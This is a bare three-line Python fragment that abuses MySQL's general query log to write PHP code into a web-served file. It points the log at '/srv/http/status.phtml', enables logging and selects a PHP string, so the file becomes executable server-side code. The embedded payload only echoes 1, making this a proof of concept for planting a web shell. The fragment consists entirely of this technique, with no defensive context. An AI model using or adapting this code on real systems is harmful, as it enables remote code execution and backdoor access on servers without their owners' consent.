cursor.execute("SET GLOBAL general_log_file='/srv/http/status.phtml'")
cursor.execute("SET GLOBAL general_log=ON")
cursor.execute("SELECT _utf8mb4 '<?php echo 1; ?>'")
